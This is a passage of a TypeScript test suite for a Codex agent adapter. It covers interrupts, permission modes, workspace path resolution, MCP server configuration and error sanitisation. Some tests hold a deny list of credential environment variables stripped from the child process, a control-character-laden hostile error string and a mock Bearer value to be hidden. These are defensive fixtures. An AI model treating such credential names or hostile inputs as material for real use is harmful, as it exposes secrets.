      const asked2 = events.filter((e) => e.type === 'question' && e.phase === 'asked')[2] as { requestId: string };
      ad.answerQuestion!(sid, asked2.requestId, null);
      assert.deepStrictEqual((await settles('skip', p2)).result, { answers: {} });
      assert.ok(events.some((e) => e.type === 'question' && e.phase === 'cancelled'));
      // spec 052 FR-178: the reason is a code on the event and in the debug log, never the question or an answer
      const cancelled = (): string[] => events.filter((e) => e.type === 'question' && e.phase === 'cancelled').map((e) => String((e as { reason?: string }).reason));
      assert.deepStrictEqual(cancelled(), ['user']);
      const p3 = req(server, 'item/tool/requestUserInput', { ...qs, itemId: 'ui3' }, child);
      await until('asked a third time', () => events.filter((e) => e.type === 'question' && e.phase === 'asked').length === 4);
      await ad.stop(sid);
      assert.deepStrictEqual((await settles('stop', p3)).result, { answers: {} });
      assert.deepStrictEqual(cancelled(), ['user', 'stop']);
      assert.ok(debug.some((m) => /question codex-q-\d+ cancelled: stop/.test(m)) && !debug.some((m) => /Which colour/.test(m)), 'a debug line with the code only');
      await ad.dispose();
    }
    // FR-151: an MCP elicitation with form fields goes to the question card; the answer is {action, content}; Stop cancels
    {
      const { server, ad, events } = make({ server: { holdTurn: true } });
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
      await ad.send(sid, { text: 'go' });
      await server.flush();
      const child = server.childOfThread(sid)!;
      const form = { threadId: sid, serverName: 'deploy', mode: 'form', message: 'Where?', requestedSchema: { type: 'object', properties: { env: { type: 'string', enum: ['staging', 'production'] }, ticket: { type: 'integer' } }, required: ['env'] } };
      const p = req(server, 'mcpServer/elicitation/request', form, child);
      await until('form asked', () => events.some((e) => e.type === 'question' && e.phase === 'asked'));
      const asked = events.find((e) => e.type === 'question' && e.phase === 'asked') as { requestId: string; elicitation?: { source?: string; fields?: Array<{ name: string }> } };
      assert.deepStrictEqual(asked.elicitation?.fields?.map((f) => f.name), ['env', 'ticket']);
      assert.strictEqual(asked.elicitation?.source, 'deploy');
      ad.answerElicitation!(sid, asked.requestId, { action: 'accept', content: { env: 'staging', ticket: 4 } });
      assert.deepStrictEqual((await settles('the form answer', p)).result, { action: 'accept', content: { env: 'staging', ticket: 4 } });
      // a required field Durbar cannot show: declined at once
      const p2 = req(server, 'mcpServer/elicitation/request', { ...form, requestedSchema: { properties: { tags: { type: 'array' } }, required: ['tags'] } }, child);
      assert.deepStrictEqual((await settles('declined', p2)).result, { action: 'decline' });
      // a URL flow, then Stop: cancel
      const p3 = req(server, 'mcpServer/elicitation/request', { threadId: sid, serverName: 'deploy', mode: 'url', message: 'Sign in', url: 'https://auth.example.com/x' }, child);
      await until('url asked', () => events.filter((e) => e.type === 'question' && e.phase === 'asked').length === 2);
      await ad.stop(sid);
      assert.deepStrictEqual((await settles('stop', p3)).result, { action: 'cancel' });
      await ad.dispose();
    }
    // FR-139: a shell command that already started keeps running after turn/interrupt (real, Codex 0.163); Aborted says so
    {
      const started = { method: 'item/started', params: { threadId: 'thr_main', item: { id: 'cmd_9', type: 'commandExecution', command: 'sleep 20', cwd: ws, status: 'inProgress' } } };
      const { server, ad, events } = make({ server: { turnScript: [started], holdTurn: true } });
      const sid = await ad.start({ workspace: ws, permissionMode: 'allow', quiet: true });
      await ad.send(sid, { text: 'go' });
      await server.flush();
      assert.ok(events.some((e) => e.type === 'toolCall' && e.phase === 'start'), 'the command started');
      await ad.interrupt(sid);
      await server.flush();
      const ab = events.filter((e) => e.type === 'status' && e.status === 'idle' && String((e as { intent?: string }).intent).startsWith('Aborted'));
      assert.strictEqual(ab.length, 1);
      assert.strictEqual((ab[0] as { intent?: string }).intent, 'Aborted (a command that already started may still finish; End session stops it)');
      await ad.dispose();
    }
    // Interrupt: pending cancelled, turn/interrupt with the turn id, one Aborted, session stays live, next turn runs
    {
      const { server, ad, events } = make({ server: { holdTurn: true } });
      const sid = await ad.start({ workspace: ws, permissionMode: 'ask', quiet: true });
      const noTurn = server.wire.length;
      await ad.interrupt(sid);
      assert.strictEqual(server.wire.length, noTurn, 'interrupt with no turn running sends nothing');
      await ad.send(sid, { text: 'go' });
      await server.flush();
      const child = server.childOfThread(sid)!;
      const p = req(server, 'item/fileChange/requestApproval', fileReq('f1'), child);
      await until('pending', () => pendingOf(events));
      events.length = 0;
      await ad.interrupt(sid);
      await server.flush();
      assert.strictEqual(((await settles('the cancel reply', p)).result as { decision: string }).decision, 'cancel');
      const ti = server.requests('turn/interrupt');
      assert.strictEqual(ti.length, 1, 'one turn/interrupt (the cancel reply does not send a second)');
      assert.deepStrictEqual(ti[0].params, { threadId: sid, turnId: 'turn_1' });
      const aborted = events.filter((e) => e.type === 'status' && e.status === 'idle' && (e as { intent?: string }).intent === 'Aborted');
      assert.strictEqual(aborted.length, 1, 'Aborted once, not doubled by the mapper');
      assert.ok(ad.isLive(sid));
      server.opts.holdTurn = false;
      events.length = 0;
      await ad.send(sid, { text: 'again' });
      await server.flush();
      const end = events[events.length - 1];
      assert.ok(end.type === 'status' && end.status === 'idle', 'a new turn runs after interrupt');
      await ad.dispose();
    }
  }

  // ---- interrupt with a pending approval and no known turn id: still cancelled, nothing sent to turn/interrupt
  {
    const ws = dir();
    const { server, ad, events } = make();
    const sid = await ad.start({ workspace: ws, permissionMode: 'ask', quiet: true });
    const p = req(server, 'item/commandExecution/requestApproval', { itemId: 'c1', command: 'ls' }, server.childOfThread(sid));
    await until('pending', () => pendingOf(events));
    await ad.interrupt(sid);
    assert.strictEqual(((await p).result as { decision: string }).decision, 'cancel', 'a pending approval is cancelled by interrupt');
    assert.strictEqual(server.requests('turn/interrupt').length, 0, 'no turn, so no turn/interrupt');
    assert.ok(ad.isLive(sid));
    assert.ok(events.some((e) => e.type === 'permission' && e.permission.state === 'denied'), 'the permission was resolved as denied');
    await ad.dispose();
  }

  // ---- FR-087 follow-ups: the cwd sent in Read-only/Ask first is the resolved one
  {
    const a = dir();
    const b = dir();
    const wsFile = path.join(dir(), 'y.code-workspace');
    fs.writeFileSync(wsFile, JSON.stringify({ folders: [{ path: a }, { path: b }] }));
    const mk = (realpath: (p: string) => string) => {
      const server = new FakeCodexServer();
      const ad = new CodexAdapter({ spawn: server.spawn, locate: async () => ({ path: BIN, version: '0.163.0' }), platform: 'linux', env: {}, realpath });
      return { server, ad };
    };
    const resolved = (p: string): string => (p === a ? a + '-real' : p);
    for (const mode of ['read-only', 'ask'] as PermissionMode[]) {
      const { server, ad } = mk(resolved);
      await ad.start({ workspace: wsFile, permissionMode: mode, quiet: true });
      const ts = server.requests('thread/start')[0].params as { cwd: string; runtimeWorkspaceRoots: string[] };
      assert.strictEqual(ts.cwd, a + '-real', `${mode}: thread/start gets the resolved cwd`);
      assert.ok(ts.runtimeWorkspaceRoots.includes(a + '-real'), `${mode}: consistent with the roots`);
      await ad.dispose();
    }
    const { server, ad } = mk(resolved);
    await ad.start({ workspace: wsFile, permissionMode: 'allow', quiet: true });
    assert.strictEqual((server.requests('thread/start')[0].params as { cwd: string }).cwd, a, 'Allow all uses the cwd as given');
    await ad.dispose();
    // the cwd cannot be resolved while another folder can: Read-only and Ask first are refused (reason plus advice, no fallback), Allow all starts
    const unresolved = (p: string): string => {
      if (p === a) throw new Error('ENOENT');
      return p;
    };
    for (const mode of ['read-only', 'ask'] as PermissionMode[]) {
      const m = mk(unresolved);
      await assert.rejects(() => m.ad.start({ workspace: wsFile, permissionMode: mode }), (e: Error) => /cannot resolve the session folder/.test(e.message) && /Check that the folder exists/.test(e.message) && noFallback(e), `${mode}: an unresolved cwd is refused`);
      assert.strictEqual(m.server.spawns.length, 0);
    }
    const m = mk(unresolved);
    await m.ad.start({ workspace: wsFile, permissionMode: 'allow', quiet: true });
    assert.strictEqual((m.server.requests('thread/start')[0].params as { cwd: string }).cwd, a);
    await m.ad.dispose();
  }

  // ---- turn id race: turn/completed before the turn/start response must not make the finished turn current
  {
    const ws = dir();
    const { server, ad } = make({ server: { completeBeforeResponse: true } });
    const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
    await ad.send(sid, { text: 'go' });
    await server.flush();
    const before = server.requests('turn/interrupt').length;
    await ad.interrupt(sid);
    assert.strictEqual(server.requests('turn/interrupt').length, before, 'a finished turn is never interrupted');
    await ad.stop(sid);
    assert.strictEqual(server.requests('turn/interrupt').length, before, 'nor by stop');
  }

  // ---- D5: the child's environment (default) is the process environment without other tools' credentials
  {
    const env = { PATH: '/bin', HOME: '/h', GH_TOKEN: 'a', GITHUB_TOKEN: 'b', GITHUB_PAT: 'x', COPILOT_GITHUB_TOKEN: 'c', ANTHROPIC_API_KEY: 'd', CLAUDE_CODE_OAUTH_TOKEN: 'e', DURBAR_LOG: 'f', DURBAR_SIM: '15', MY_SERVICE_PASSWORD: 'g', AWS_SECRET_ACCESS_KEY: 'h', OPENAI_API_KEY: 'k', CODEX_HOME: '/c', HTTPS_PROXY: 'http://p', NO_PROXY: 'x', SSL_CERT_FILE: '/ca', NODE_EXTRA_CA_CERTS: '/ca2', USERPROFILE: 'u', APPDATA: 'a', TMPDIR: '/t' };
    const out = codexChildEnv(env);
    for (const k of ['GH_TOKEN', 'GITHUB_TOKEN', 'GITHUB_PAT', 'COPILOT_GITHUB_TOKEN', 'ANTHROPIC_API_KEY', 'CLAUDE_CODE_OAUTH_TOKEN', 'DURBAR_LOG', 'DURBAR_SIM', 'MY_SERVICE_PASSWORD', 'AWS_SECRET_ACCESS_KEY']) assert.ok(!(k in out), `${k} is dropped`);
    for (const k of ['PATH', 'HOME', 'OPENAI_API_KEY', 'CODEX_HOME', 'HTTPS_PROXY', 'NO_PROXY', 'SSL_CERT_FILE', 'NODE_EXTRA_CA_CERTS', 'USERPROFILE', 'APPDATA', 'TMPDIR']) assert.strictEqual(out[k], (env as Record<string, string>)[k], `${k} is kept`);
    // the default of the adapter: what reaches spawn
    const names = ['GH_TOKEN', 'ANTHROPIC_API_KEY', 'OPENAI_API_KEY', 'HTTPS_PROXY'];
    const saved = names.map((n) => process.env[n]);
    process.env.GH_TOKEN = 'planted-gh';
    process.env.ANTHROPIC_API_KEY = 'planted-anthropic';
    process.env.OPENAI_API_KEY = 'planted-openai';
    process.env.HTTPS_PROXY = 'http://proxy.test:3128';
    try {
      const server = new FakeCodexServer();
      const ad = new CodexAdapter({ spawn: server.spawn, locate: async () => ({ path: BIN, version: '0.163.0' }), platform: 'linux' });
      await ad.start({ workspace: dir(), quiet: true });
      const e = server.spawns[0].options.env!;
      assert.ok(!('GH_TOKEN' in e) && !('ANTHROPIC_API_KEY' in e), 'GH_TOKEN and ANTHROPIC_API_KEY are not passed to the child');
      assert.strictEqual(e.OPENAI_API_KEY, 'planted-openai');
      assert.strictEqual(e.HTTPS_PROXY, 'http://proxy.test:3128');
      await ad.dispose();
    } finally {
      names.forEach((n, i) => (saved[i] === undefined ? delete process.env[n] : (process.env[n] = saved[i])));
    }
  }

  // ---- FR-143: a known session that is not live restarts by resuming its own thread (End session, a crash), never a new thread
  {
    const ws = dir();
    const { server, ad, events } = make();
    const tid = await ad.start({ workspace: ws, quiet: true });
    await ad.stop(tid);
    await ad.start({ workspace: ws, sessionId: 'agent-9', quiet: true });
    const thread9 = ad.resumeIdOf!('agent-9');
    assert.ok(thread9 && thread9 !== 'agent-9', 'a named session runs on its own Codex thread');
    server.save(thread9);
    await ad.stop('agent-9');
    assert.strictEqual(ad.resumeIdOf!('agent-9'), thread9, 'the thread id is kept after stop (what main remembers for a restart)');
    const starts = server.requests('thread/start').length;
    assert.strictEqual(await ad.start({ workspace: ws, sessionId: 'agent-9', quiet: true }), 'agent-9');
    assert.strictEqual(server.requests('thread/start').length, starts, 'no new thread');
    assert.strictEqual((server.requests('thread/resume').pop()!.params as { threadId: string }).threadId, thread9, 'the same thread is resumed');
    events.length = 0;
    await ad.send('agent-9', { text: 'again' });
    await server.flush();
    assert.ok(events.some((e) => e.type === 'status' && e.status === 'idle'), 'it runs turns');
    await ad.dispose();
  }

  // ---- FR-144: mode switch. Durbar's approvals at once; Codex from the next message, on a fresh child resuming the thread
  {
    const ws = dir();
    const { server, ad, events } = make();
    const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
    server.save(sid);
    assert.deepStrictEqual(ad.setPermMode!(sid, 'allow'), { pending: 0 });
    const spawns = server.spawns.length;
    await ad.send(sid, { text: 'write it' });
    await server.flush();
    assert.strictEqual(server.spawns.length, spawns + 1, 'a fresh child');
    assert.strictEqual((server.requests('thread/resume').pop()!.params as { threadId: string }).threadId, sid, 'the same thread');
    const tp = server.requests('turn/start').pop()!.params as Record<string, unknown>;
    assert.deepStrictEqual(tp.sandboxPolicy, { type: 'dangerFullAccess' }, 'the next turn runs in the new mode');
    assert.ok(!events.some((e) => e.type === 'status' && e.status === 'stopped'), 'the relaunch is silent');
    await ad.dispose();
  }
  {
    // a stricter mode during a running turn interrupts it
    const ws = dir();
    const { server, ad } = make({ server: { holdTurn: true } });
    const sid = await ad.start({ workspace: ws, permissionMode: 'allow', quiet: true });
    await ad.send(sid, { text: 'go' });
    await server.flush();
    ad.setPermMode!(sid, 'read-only');
    await server.flush();
    assert.strictEqual(server.requests('turn/interrupt').length, 1, 'the running Allow all turn is interrupted');
    await ad.dispose();
  }

  // ---- start races: a second concurrent start of the same id is refused; stop during start cancels it
  {
    const ws = dir();
    const a = make();
    const p1 = a.ad.start({ workspace: ws, sessionId: 'X', quiet: true });
    const p2 = a.ad.start({ workspace: ws, sessionId: 'X', quiet: true });
    await assert.rejects(() => p2, /already running/, 'a concurrent start of the same id is refused');
    assert.strictEqual(await settles('the first start', p1), 'X');
    assert.strictEqual(a.server.spawns.length, 1, 'only one child');
    await a.ad.dispose();

    const b = make({ server: { holdInitialize: true } });
    const p = b.ad.start({ workspace: ws, sessionId: 'X', quiet: true });
    const failed = p.then(() => 'started', (e: Error) => e.message);
    await until('the child spawned', () => (b.server.spawns.length ? true : undefined));
    const stopped = b.ad.stop('X');
    b.server.releaseInitialize();
    assert.match(await settles('the cancelled start', failed), /stopped while starting/);
    await settles('stop during start', stopped);
    await b.server.flush();
    await settle();
    assert.strictEqual(b.ad.isLive('X'), false, 'a cancelled start never registers');
    assert.deepStrictEqual(b.server.live, [], 'its child is closed');
    assert.strictEqual(b.server.requests('thread/start').length, 0, 'no thread was started');
    assert.deepStrictEqual(b.events, [], 'no event');
  }

  // ---- interrupt before the turn id is known: sent as soon as it is, Aborted once
  {
    const ws = dir();
    const { server, ad, events } = make({ server: { holdTurnStart: true, holdTurn: true } });
    const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
    const sent = ad.send(sid, { text: 'go' });
    await until('turn/start on the wire', () => (server.requests('turn/start').length ? true : undefined));
    events.length = 0;
    await settles('interrupt', ad.interrupt(sid));
    assert.strictEqual(server.requests('turn/interrupt').length, 0, 'the turn id is unknown: nothing sent yet');
    server.releaseTurnStart();
    await settles('send', sent);
    await until('turn/interrupt', () => (server.requests('turn/interrupt').length ? true : undefined));
    await server.flush();
    assert.deepStrictEqual(server.requests('turn/interrupt')[0].params, { threadId: sid, turnId: 'turn_1' });
    assert.strictEqual(server.requests('turn/interrupt').length, 1);
    await settle();
    assert.strictEqual(events.filter((e) => e.type === 'status' && e.status === 'idle' && (e as { intent?: string }).intent === 'Aborted').length, 1, 'Aborted once');
    assert.ok(ad.isLive(sid));
    await ad.dispose();
  }

  // ---- cwd versus roots (Read-only and Ask first), and a real symlink
  {
    const a = dir();
    const b = dir();
    const wsFile = path.join(dir(), 'z.code-workspace');
    fs.writeFileSync(wsFile, JSON.stringify({ folders: [{ path: a }, { path: b }] }));
    const root = path.parse(os.tmpdir()).root;
    const mk = (realpath: (p: string) => string) => {
      const server = new FakeCodexServer();
      const ad = new CodexAdapter({ spawn: server.spawn, locate: async () => ({ path: BIN, version: '0.163.0' }), platform: 'linux', env: {}, realpath });
      return { server, ad };
    };
    // the first folder (the cwd) resolves to the filesystem root, the second is fine: the roots are not empty, but the cwd is not among them
    const toRoot = (p: string): string => (p === a ? root : p);
    for (const mode of ['read-only', 'ask'] as PermissionMode[]) {
      const m = mk(toRoot);
      await assert.rejects(() => m.ad.start({ workspace: wsFile, permissionMode: mode }), (e: Error) => /not among the folders/.test(e.message) && /Add the project folder itself/.test(e.message) && noFallback(e), `${mode}: a cwd outside the roots is refused`);
      assert.strictEqual(m.server.spawns.length, 0);
    }
    const m = mk(toRoot);
    await m.ad.start({ workspace: wsFile, permissionMode: 'allow', quiet: true });
    await m.ad.dispose();

    // real symlinks (POSIX; skipped where the OS does not allow creating one)
    const target = dir();
    const link = path.join(dir(), 'link');
    const rootLink = path.join(dir(), 'rootlink');
    let linked = true;
    try {
      fs.symlinkSync(target, link, 'dir');
      fs.symlinkSync(root, rootLink, 'dir');
    } catch {
      linked = false;
      console.log('codex adapter: symlink cases skipped (cannot create a symlink here)');
    }
    if (linked) {
      const real = fs.realpathSync.native(target);
      const s1 = make();
      await s1.ad.start({ workspace: link, permissionMode: 'read-only', quiet: true });
      const ts = s1.server.requests('thread/start')[0].params as { cwd: string; runtimeWorkspaceRoots: string[] };
      assert.strictEqual(ts.cwd, real, 'the symlink is resolved in cwd');
      assert.deepStrictEqual(ts.runtimeWorkspaceRoots, [real], 'and in the roots');
      await s1.ad.dispose();
      for (const mode of ['read-only', 'ask'] as PermissionMode[]) {
        const s2 = make();
        await assert.rejects(() => s2.ad.start({ workspace: rootLink, permissionMode: mode }), (e: Error) => /no folder/.test(e.message) && noFallback(e), `${mode}: a folder that is a real symlink to the filesystem root is refused`);
        assert.strictEqual(s2.server.spawns.length, 0);
      }
    }
  }

  // ---- start errors are short and clean; dispose during start leaks no child; the second Read-only lock
  {
    const ws = dir();
    // a huge, control-laden server error
    const evil = 'bad\u0000\u001b[31m\n' + 'x'.repeat(5000);
    {
      const s = make({ server: { refusePermissions: true, threadStartError: evil } });
      await assert.rejects(() => s.ad.start({ workspace: ws, permissionMode: 'read-only' }), (e: Error) => /refused the session settings/.test(e.message) && e.message.length < 360 && !/[\u0000-\u001f\u007f-\u009f]/.test(e.message), 'a refusal is capped and has no control characters');
    }
    { // spec 120 FR-449: a held value cut by the 300-character cut of a refusal that also gets Durbar's sandbox hint: the cut reason ends the message, so `hideHeld` finds the piece
      const held = 'Bea' + 'rer ' + 'Zq7' + 'Lm2Kx9Pw4';
      const reason = 'bwrap: loopback failed ' + 'x'.repeat(300 - 'bwrap: loopback failed '.length - ' auth='.length - 9) + ' auth=' + held; // the value crosses character 300
      const s = make({ server: { refusePermissions: true, threadStartError: reason } });
      await assert.rejects(() => s.ad.start({ workspace: ws, permissionMode: 'read-only' }), (e: Error) => {
        assert.ok(/Linux sandbox/.test(e.message) && e.message.endsWith(reason.slice(0, 300)), `the hint comes before the cut reason: ${e.message.slice(-40)}`);
        const hidden = hideHeld(e.message, [held]);
        assert.ok(!hidden.includes('Bearer') && !hidden.includes('Zq7'), `a held value cut at the end is hidden: ${hidden.slice(-30)}`);
        return true;
      });
    }
    const hs = make({ server: { initializeErrorText: evil, initialize: 'error' } });
    await assert.rejects(() => hs.ad.start({ workspace: ws, permissionMode: 'allow' }), (e: Error) => /could not be started/.test(e.message) && e.message.length < 360 && !/[\u0000-\u001f\u007f-\u009f]/.test(e.message));

    // dispose racing a slow start
    const d = make({ server: { holdInitialize: true } });
    const p = d.ad.start({ workspace: ws, permissionMode: 'allow', quiet: true });
    const outcome = p.then(() => 'started', (e: Error) => e.message);
    await until('the child spawned', () => (d.server.spawns.length ? true : undefined));
    const disposed = d.ad.dispose();
    d.server.releaseInitialize();
    assert.match(await settles('the start', outcome), /shut down/, 'a start racing dispose is rejected');
    await settles('dispose', disposed);
    await d.server.flush();
    await settle();
    assert.deepStrictEqual(d.server.live, [], 'no child is leaked');
    assert.strictEqual(d.server.requests('thread/start').length, 0);

    // Read-only is double-locked: even if the broker approved, codexReply declines
    const r = make();
    const sid = await r.ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
    const live = (r.ad as unknown as { sessions: Map<string, { broker: { request: () => Promise<unknown> } }> }).sessions.get(sid)!;
    live.broker.request = async () => ({ kind: 'approve-once' });
    const rep = await req(r.server, 'item/fileChange/requestApproval', { itemId: 'f1', changes: [{ path: path.join(ws, 'a.txt') }] }, r.server.childOfThread(sid));
    assert.strictEqual((rep.result as { decision: string }).decision, 'decline', 'a bypassed broker still gets decline in Read-only');
    await r.ad.dispose();
  }

  // ---- FR-098 / criterion 9: every Codex fixture replayed through the adapter equals its `expected`
  {
    const fxDir = path.join(__dirname, '..', '..', 'scripts', 'fixtures', 'codex');
    const names = fs.readdirSync(fxDir).filter((f) => f.endsWith('.json'));
    assert.ok(names.length >= 9, 'the synthetic fixtures are present');
    for (const f of names) {
      const fx = JSON.parse(fs.readFileSync(path.join(fxDir, f), 'utf8')) as { provenance: string; notifications: Array<{ method: string; params?: unknown }>; expected: unknown[] };
      assert.strictEqual(fx.provenance, 'synthetic', `${f}: still marked synthetic`);
      const ws = dir();
      const { server, ad, events } = make({ server: { turnScript: fx.notifications } });
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
      events.length = 0;
      await ad.send(sid, { text: 'go' });
      await server.flush();
      const got = events.map(strip);
      assert.deepStrictEqual(got[0], { type: 'status', status: 'working', intent: 'Thinking' }, `${f}: the adapter's own leading working`);
      const want = fx.expected.map((e) => e as Record<string, unknown>);
      // The fixture's own first thread/started ("Ready in /work/app") belongs to thread/start here, and a fixture with no turn/completed gets one from the fake.
      if (fx.notifications[0]?.method === 'thread/started') {
        const first = want[0];
        assert.ok(first && first.type === 'status' && first.status === 'idle' && String(first.intent).startsWith('Ready in'), `${f}: the first expected event is the Ready idle of thread/started`);
        want.shift();
      }
      if (!fx.notifications.some((n) => n.method === 'turn/completed')) want.push({ type: 'status', status: 'idle' });
      // FR-147: the adapter itself turns mcpServer/startupStatus/updated into `mcp` events; the mapper fixtures do not cover them
      assert.deepStrictEqual(got.slice(1).filter((e) => (e as { type: string }).type !== 'mcp'), want, `${f}: adapter events equal the fixture's expected list`);
      await ad.dispose();
    }
  }

  // ---- spec 019 T726: `thread/start` has no entry without a transport for a name outside Codex's merged config (Codex refuses the thread over one)
  {
    type Ad = typeof CodexAdapter;
    type Entries = Record<string, Record<string, unknown>> | undefined;
    const echo = { echo: { type: 'stdio' as const, command: 'node' } };
    const open = (C: Ad): { server: FakeCodexServer; ad: CodexAdapter; sent: () => Entries } => {
      const server = new FakeCodexServer({});
      server.configMcpNames = ['own'];
      const ad = new C({ spawn: server.spawn, locate: async () => ({ path: BIN, version: '0.163.0' }), platform: 'linux', env: {}, appVersion: '9.9.9', closeGraceMs: 20, killGraceMs: 20 });
      return { server, ad, sent: () => (server.requests('thread/start').pop()?.params as { config?: { mcp_servers?: Entries } } | undefined)?.config?.mcp_servers };
    };
    const noBare = async (C: Ad): Promise<void> => {
      const { ad, sent } = open(C);
      const started = ad.start({ workspace: dir(), permissionMode: 'read-only', quiet: true, mcpServers: echo, disabledMcpServers: ['wiki', 'own'], disabledMcpTools: { copilotsrv: ['t'], own: ['t'], echo: ['t'] } });
      await started.catch(() => undefined);
      const e = sent();
      await ad.dispose();
      assert.deepStrictEqual(e, { echo: { command: 'node', disabled_tools: ['t'] }, own: { enabled: false, disabled_tools: ['t'] } }, 'thread/start: no entry without a transport for a name Codex does not have');
      await started;
    };
    // only a tool is switched off, no server: Codex is asked too
    const toolsOnly = async (C: Ad): Promise<void> => {
      const { ad, sent } = open(C);
      const started = ad.start({ workspace: dir(), permissionMode: 'read-only', quiet: true, mcpServers: echo, disabledMcpServers: [], disabledMcpTools: { copilotsrv: ['t'] } });
      await started.catch(() => undefined);
      const e = sent();
      await ad.dispose();
      assert.deepStrictEqual(e, { echo: { command: 'node' } }, 'thread/start, only tools off: no entry for a server Codex does not have');
      await started;
    };
    // `config/read` never answers: the start goes on at the limit, with the names main knows
    const deadline = async (C: Ad): Promise<void> => {
      const { server, ad, sent } = open(C);
      server.configReadNever = true;
      (ad as unknown as { mcpContextLimitMs: number }).mcpContextLimitMs = 40;
      const started = ad.start({ workspace: dir(), permissionMode: 'read-only', quiet: true, mcpServers: echo, disabledMcpServers: ['wiki', 'own'], mcpFallback: { configured: ['own'], chat: [] } });
      started.catch(() => undefined); // a start that hangs is ended by `dispose`
      let timer: ReturnType<typeof setTimeout> | undefined;
      const first = await Promise.race([started.then(() => 'started'), new Promise<string>((r) => { timer = setTimeout(() => r('still waiting'), 3000); })]);
      clearTimeout(timer);
      const e = sent();
      await ad.dispose();
      assert.strictEqual(first, 'started', 'a config/read without an answer does not hold the start');
      assert.deepStrictEqual(e, { echo: { command: 'node' }, own: { enabled: false } }, 'no answer: the names main knows');
    };
    for (const check of [noBare, toolsOnly, deadline]) await check(CodexAdapter);
    const file = require.resolve('../src/adapters/codex');
    const src = fs.readFileSync(file, 'utf8');
    const mutants: [string, string, string, (C: Ad) => Promise<void>, RegExp][] = [
      ['the adapter does not say what Codex has', 'options.disabledMcpTools, configured)', 'options.disabledMcpTools)', noBare, /no entry without a transport for a name Codex does not have/],
      ['switched-off tools do not make it ask', ', ...Object.keys(options.disabledMcpTools ?? {})].some(', '].some(', toolsOnly, /only tools off: no entry for a server Codex does not have/],
      ['no deadline', 'await Promise.race([read, expired])', 'await read', deadline, /does not hold the start/],
    ];
    for (const [k, [name, from, to, check, re]] of mutants.entries()) {
      assert.strictEqual(src.split(from).length, 2, `the anchor of the mutant is there once: ${name}`);
      const copy = file.replace(/\.js$/, `.mutant-t726-${process.pid}-${k}.js`);
      try {
        fs.writeFileSync(copy, src.replace(from, () => to));
        // eslint-disable-next-line @typescript-eslint/no-require-imports
        await assert.rejects(check((require(copy) as { CodexAdapter: Ad }).CodexAdapter), re, `mutant: ${name}`);
      } finally { fs.rmSync(copy, { force: true }); }
    }
  }

  // ---- spec 012 FR-164 (issue #1077): no status read lists without `serverName` (Codex 0.163.0 starts a copy of every local server for it)
  {
    type Row = { name: string; status: string; errorClass?: string };
    const item = (name: string, over: Record<string, unknown> = {}): unknown => ({ name, authStatus: 'unsupported', runtimeStatus: 'connected', tools: { t: { name: 't', inputSchema: {} } }, resources: [], resourceTemplates: [], ...over });
    const lists = (server: FakeCodexServer): Array<Record<string, unknown>> => server.requests('mcpServerStatus/list').map((r) => r.params as Record<string, unknown>);
    const bare = (server: FakeCodexServer): number => lists(server).filter((p) => typeof p.serverName !== 'string').length;
    const asked = (server: FakeCodexServer, n: string): number => lists(server).filter((p) => p.serverName === n).length;
    const lastOf = (events: Array<{ type: string }>): Row[] => (events.filter((e) => e.type === 'mcp').pop() as { servers: Row[] } | undefined)?.servers ?? [];
    const mcpEvents = (events: Array<{ type: string }>): number => events.filter((e) => e.type === 'mcp').length;
    const challenge = (server: FakeCodexServer, sid: string, id: string, srv: string): void => server.notifyAll('item/completed', { threadId: sid, item: { id, type: 'mcpToolCall', server: srv, tool: 't', status: 'failed', arguments: {}, error: { message: 'MCP OAuth challenge required (HTTP 401)' } } });
    const sent = { d1: { type: 'stdio' as const, command: 'node' }, 'bad name': { type: 'stdio' as const, command: 'node' } };

    // 1. a loud start with a user server Durbar never sent (config.toml): its sign-in state comes from its own list item (FR-060), by name
    {
      const { server, ad, events } = make();
      server.configMcpNames = ['u1', 'u_off'];
      server.mcpList = [item('d1'), item('u1', { authStatus: 'notLoggedIn' }), item('u_off', { runtimeStatus: 'disabled' })];
      const sid = await ad.start({ workspace: dir(), permissionMode: 'read-only', mcpServers: sent, disabledMcpServers: ['u_off'] });
      await until('start list', () => (mcpEvents(events) > 0) || undefined);
      const got = Object.fromEntries(lastOf(events).map((r) => [r.name, r.status]));
      assert.deepStrictEqual(got, { u_off: 'disabled', d1: 'connected', u1: 'needs-auth' }, 'the user server (notLoggedIn) reads needs-auth; the one switched off reads disabled');
      assert.strictEqual(bare(server), 0, 'start: every list names a server');
      assert.strictEqual(asked(server, 'u_off'), 0, 'a server switched off is not asked about');
      assert.strictEqual(asked(server, 'bad name'), 0, 'a name Codex was never sent is not asked about (the codexMcpConfig filter)');
      // 2. the context figures and one server's tools: by name, and not for a server switched off (kills the disabled filter)
      const before = lists(server).length;
      assert.deepStrictEqual((await ad.mcpContext!(sid)).servers.map((x) => x.name).sort(), ['d1', 'u1']);
      assert.ok(lists(server).slice(before).every((p) => typeof p.serverName === 'string' && p.serverName !== 'u_off'), 'context: by name, none for the one switched off');
      assert.strictEqual((await ad.listMcpTools!(sid, 'u1')).length, 1);
      // 3. a switch of the user server that is off, then the next message (a fresh child): its row stays, so it can be switched back on
      await ad.setMcpEnabled!(sid, 'u1', false);
      await ad.send(sid, { text: 'next' });
      await server.flush();
      await settle(80);
      const after = Object.fromEntries(lastOf(events).map((r) => [r.name, r.status]));
      assert.deepStrictEqual(after, { u_off: 'disabled', d1: 'connected', u1: 'disabled' }, 'switched-off user servers keep their rows after a switch');
      assert.strictEqual(bare(server), 0, 'no path listed without serverName');
      await ad.dispose();
    }
    // 4. nothing is known: nothing is asked about but codex_apps, nothing is said; a name announced later is read by name (needs-auth shows)
    {
      const { server, ad, events } = make();
      server.mcpList = [item('late', { authStatus: 'notLoggedIn' })];
      const sid = await ad.start({ workspace: dir(), permissionMode: 'read-only' });
      await server.flush();
      await settle(60);
      assert.strictEqual(mcpEvents(events), 0, 'no server known: no mcp event (kills dropping the empty return)');
      assert.deepStrictEqual(lists(server).map((p) => p.serverName), ['codex_apps']);
      server.notifyAll('mcpServer/startupStatus/updated', { name: 'late', status: 'ready', threadId: sid });
      await until('late read', () => (lastOf(events).some((r) => r.name === 'late' && r.status === 'needs-auth')) || undefined);
      assert.strictEqual(bare(server), 0);
      // a name over 64 characters is not tracked (a cut name could never be read back)
      const n0 = lists(server).length;
